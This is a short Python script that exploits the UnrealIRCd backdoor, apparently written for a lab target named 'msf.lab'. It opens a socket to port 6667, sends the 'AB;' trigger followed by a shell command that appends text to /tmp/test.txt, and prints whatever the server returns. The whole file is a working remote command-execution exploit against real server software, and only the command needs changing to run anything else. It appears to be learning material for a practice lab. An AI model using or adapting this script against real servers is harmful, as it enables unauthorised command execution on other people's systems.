import socket #:)
# PORTS 6667/6697 are unrealIRCd.
# AB followed by a command

backdoor = socket.create_connection(("msf.lab", 6667), 4)
backdoor.sendall(b"AB;echo hello >> /tmp/test.txt\n")

backdoor.settimeout(2)
while True:
    try:
        chunk = backdoor.recv(4096)
    except socket.timeout:
        break
    if not chunk:
        break
    print (chunk.decode(errors="replace"))
